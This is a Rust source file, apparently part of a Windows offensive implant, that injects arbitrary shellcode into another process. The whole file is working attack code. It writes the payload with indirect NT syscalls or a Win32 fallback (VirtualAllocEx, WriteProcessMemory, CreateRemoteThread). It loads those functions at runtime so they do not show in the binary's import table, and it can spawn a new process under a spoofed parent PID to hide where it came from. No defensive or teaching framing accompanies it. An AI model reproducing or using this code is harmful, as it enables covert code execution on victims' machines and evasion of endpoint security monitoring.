// injection.rs
// Shellcode injection dispatcher using indirect NT syscalls.
//
// Consumes a TargetResult from target_select:
//   Existing(pid)  — opens the running process and injects directly.
//   ToSpawn(path)  — spawns with PPID spoof, waits, then injects.
//
// Process creation (CreateProcessW) is NOT gated on syscall resolution.
// Injection uses NT syscalls when available, falls back to Win32 otherwise.

use std::ffi::c_void;
use std::ptr::null_mut;

use windows::Win32::System::Threading::{
    PROCESS_INFORMATION, STARTUPINFOEXW, STARTUPINFOW,
    LPPROC_THREAD_ATTRIBUTE_LIST, EXTENDED_STARTUPINFO_PRESENT,
};

use crate::dynload;
use crate::syscall::{
    init_syscalls,
    nt_alloc_virtual_memory,
    nt_write_virtual_memory,
    nt_protect_virtual_memory,
    nt_create_thread_ex,
};
use crate::target_select::{find_inject_target, TargetResult};
use crate::utils::to_wide_null;

const PARENT_PROCESS_ATTR: usize = 0x00020000;
const PROCESS_ALL_ACCESS:  u32   = 0x001FFFFF;
const INJECT_ACCESS:       u32   = 0x0002 | 0x0008 | 0x0020;
const PAGE_READWRITE:      u32   = 0x04;
const PAGE_EXECUTE_READ:   u32   = 0x20;
const MEM_COMMIT_RESERVE:  u32   = 0x3000;
const THREAD_ALL_ACCESS:   u32   = 0x001FFFFF;

pub fn inject(parent_pid: u32, shellcode: &[u8]) -> Result<(), String> {
    let target = find_inject_target().ok_or("no injectable target found")?;
    match target {
        TargetResult::Existing(pid) => inject_existing(pid, shellcode),
        TargetResult::ToSpawn(path) => inject_spawned(parent_pid, &path, shellcode),
    }
}

// ── NT syscall injection (preferred) ─────────────────────────────────────────

unsafe fn inject_nt(proc: *mut c_void, shellcode: &[u8]) -> Result<(), String> {
    let fn_close = dynload::close_handle().ok_or("CloseHandle")?;

    let mut base: *mut c_void = null_mut();
    let mut region_size = shellcode.len();
    let status = nt_alloc_virtual_memory(
        proc, &mut base, 0, &mut region_size,
        MEM_COMMIT_RESERVE, PAGE_READWRITE,
    );
    if status < 0 || base.is_null() {
        return Err(format!("NtAllocateVirtualMemory: {:#x}", status as u32));
    }

    let status = nt_write_virtual_memory(
        proc, base,
        shellcode.as_ptr() as *const c_void, shellcode.len(), null_mut(),
    );
    if status < 0 {
        return Err(format!("NtWriteVirtualMemory: {:#x}", status as u32));
    }

    let mut protect_base = base;
    let mut protect_size = shellcode.len();
    let mut old: u32 = 0;
    nt_protect_virtual_memory(proc, &mut protect_base, &mut protect_size, PAGE_EXECUTE_READ, &mut old);

    let mut h_thread: *mut c_void = null_mut();
    let status = nt_create_thread_ex(
        &mut h_thread, THREAD_ALL_ACCESS, null_mut(),
        proc, base as *const c_void, null_mut(),
        0, 0, 0, 0, null_mut(),
    );
    if status >= 0 && !h_thread.is_null() {
        let _ = fn_close(h_thread);
    }

    Ok(())
}

// ── Win32 fallback injection ──────────────────────────────────────────────────

unsafe fn inject_win32(proc: *mut c_void, shellcode: &[u8]) -> Result<(), String> {
    let fn_valloc_ex   = dynload::virtual_alloc_ex()    .ok_or("VirtualAllocEx")?;
    let fn_vprotect_ex = dynload::virtual_protect_ex()  .ok_or("VirtualProtectEx")?;
    let fn_write_mem   = dynload::write_process_memory().ok_or("WriteProcessMemory")?;
    let fn_crt         = dynload::create_remote_thread().ok_or("CreateRemoteThread")?;
    let fn_close       = dynload::close_handle()        .ok_or("CloseHandle")?;

    let mem = fn_valloc_ex(proc, null_mut(), shellcode.len(), MEM_COMMIT_RESERVE, PAGE_READWRITE);
    if mem.is_null() { return Err("VirtualAllocEx failed".into()); }

    if fn_write_mem(proc, mem, shellcode.as_ptr() as *const c_void, shellcode.len(), null_mut()) == 0 {
        return Err("WriteProcessMemory failed".into());
    }

    let mut old: u32 = 0;
    fn_vprotect_ex(proc, mem, shellcode.len(), PAGE_EXECUTE_READ, &mut old);

    let h_thread = fn_crt(proc, null_mut(), 0, Some(std::mem::transmute(mem)), null_mut(), 0, null_mut());
    if !h_thread.is_null() { let _ = fn_close(h_thread); }

    Ok(())
}

// ── Shared dispatch ───────────────────────────────────────────────────────────

unsafe fn do_inject(proc: *mut c_void, shellcode: &[u8]) -> Result<(), String> {
    if init_syscalls() {
        inject_nt(proc, shellcode)
    } else {
        inject_win32(proc, shellcode)
    }
}

// ── Path A: inject into an already-running process ────────────────────────────

fn inject_existing(pid: u32, shellcode: &[u8]) -> Result<(), String> {
    unsafe {
        let fn_open  = dynload::open_process().ok_or("OpenProcess")?;
        let fn_close = dynload::close_handle().ok_or("CloseHandle")?;

        let handle = fn_open(INJECT_ACCESS, 0, pid);
        if handle.is_null() { return Err("OpenProcess failed".into()); }

        let result = do_inject(handle, shellcode);
        let _ = fn_close(handle);
        result
    }
}

// ── Path B: spawn a new process with PPID spoof then inject ───────────────────

fn inject_spawned(parent_pid: u32, target_path: &str, shellcode: &[u8]) -> Result<(), String> {
    unsafe {
        let fn_open_process   = dynload::open_process()           .ok_or("OpenProcess")?;
        let fn_close_handle   = dynload::close_handle()           .ok_or("CloseHandle")?;
        let fn_init_attr      = dynload::init_proc_thread_attr()  .ok_or("InitializeProcThreadAttributeList")?;
        let fn_update_attr    = dynload::update_proc_thread_attr().ok_or("UpdateProcThreadAttribute")?;
        let fn_delete_attr    = dynload::delete_proc_thread_attr().ok_or("DeleteProcThreadAttributeList")?;
        let fn_create_process = dynload::create_process_w()       .ok_or("CreateProcessW")?;
        let fn_sleep          = dynload::sleep()                  .ok_or("Sleep")?;

        let parent_handle = fn_open_process(PROCESS_ALL_ACCESS, 0, parent_pid);
        if parent_handle.is_null() { return Err("OpenProcess (parent) failed".into()); }

        let mut attr_size: usize = 0;
        fn_init_attr(null_mut(), 1, 0, &mut attr_size);
        let mut attr_buf = vec![0u8; attr_size];
        let attr_list    = attr_buf.as_mut_ptr() as *mut c_void;

        if fn_init_attr(attr_list, 1, 0, &mut attr_size) == 0 {
            let _ = fn_close_handle(parent_handle);
            return Err("InitializeProcThreadAttributeList failed".into());
        }

        if fn_update_attr(
            attr_list, 0, PARENT_PROCESS_ATTR,
            &parent_handle as *const *mut c_void as *const c_void,
            std::mem::size_of::<*mut c_void>(),
            null_mut(), null_mut(),
        ) == 0 {
            fn_delete_attr(attr_list);
            let _ = fn_close_handle(parent_handle);
            return Err("UpdateProcThreadAttribute failed".into());
        }

        let mut si_ex: STARTUPINFOEXW = std::mem::zeroed();
        si_ex.StartupInfo.cb  = std::mem::size_of::<STARTUPINFOEXW>() as u32;
        si_ex.lpAttributeList = LPPROC_THREAD_ATTRIBUTE_LIST(attr_list as *mut _);

        let mut pi: PROCESS_INFORMATION = std::mem::zeroed();
        let mut path_wide = to_wide_null(target_path);

        if fn_create_process(
            null_mut(), path_wide.as_mut_ptr(),
            null_mut(), null_mut(), 0,
            EXTENDED_STARTUPINFO_PRESENT.0,
            null_mut(), null_mut(),
            &si_ex as *const STARTUPINFOEXW as *const STARTUPINFOW,
            &mut pi,
        ) == 0 {
            fn_delete_attr(attr_list);
            let _ = fn_close_handle(parent_handle);
            return Err("CreateProcessW failed".into());
        }

        fn_sleep(500);

        let result = do_inject(pi.hProcess.0 as *mut c_void, shellcode);

        fn_delete_attr(attr_list);
        let _ = fn_close_handle(parent_handle);
        let _ = fn_close_handle(pi.hProcess.0 as *mut c_void);
        let _ = fn_close_handle(pi.hThread.0 as *mut c_void);

        result
    }
}
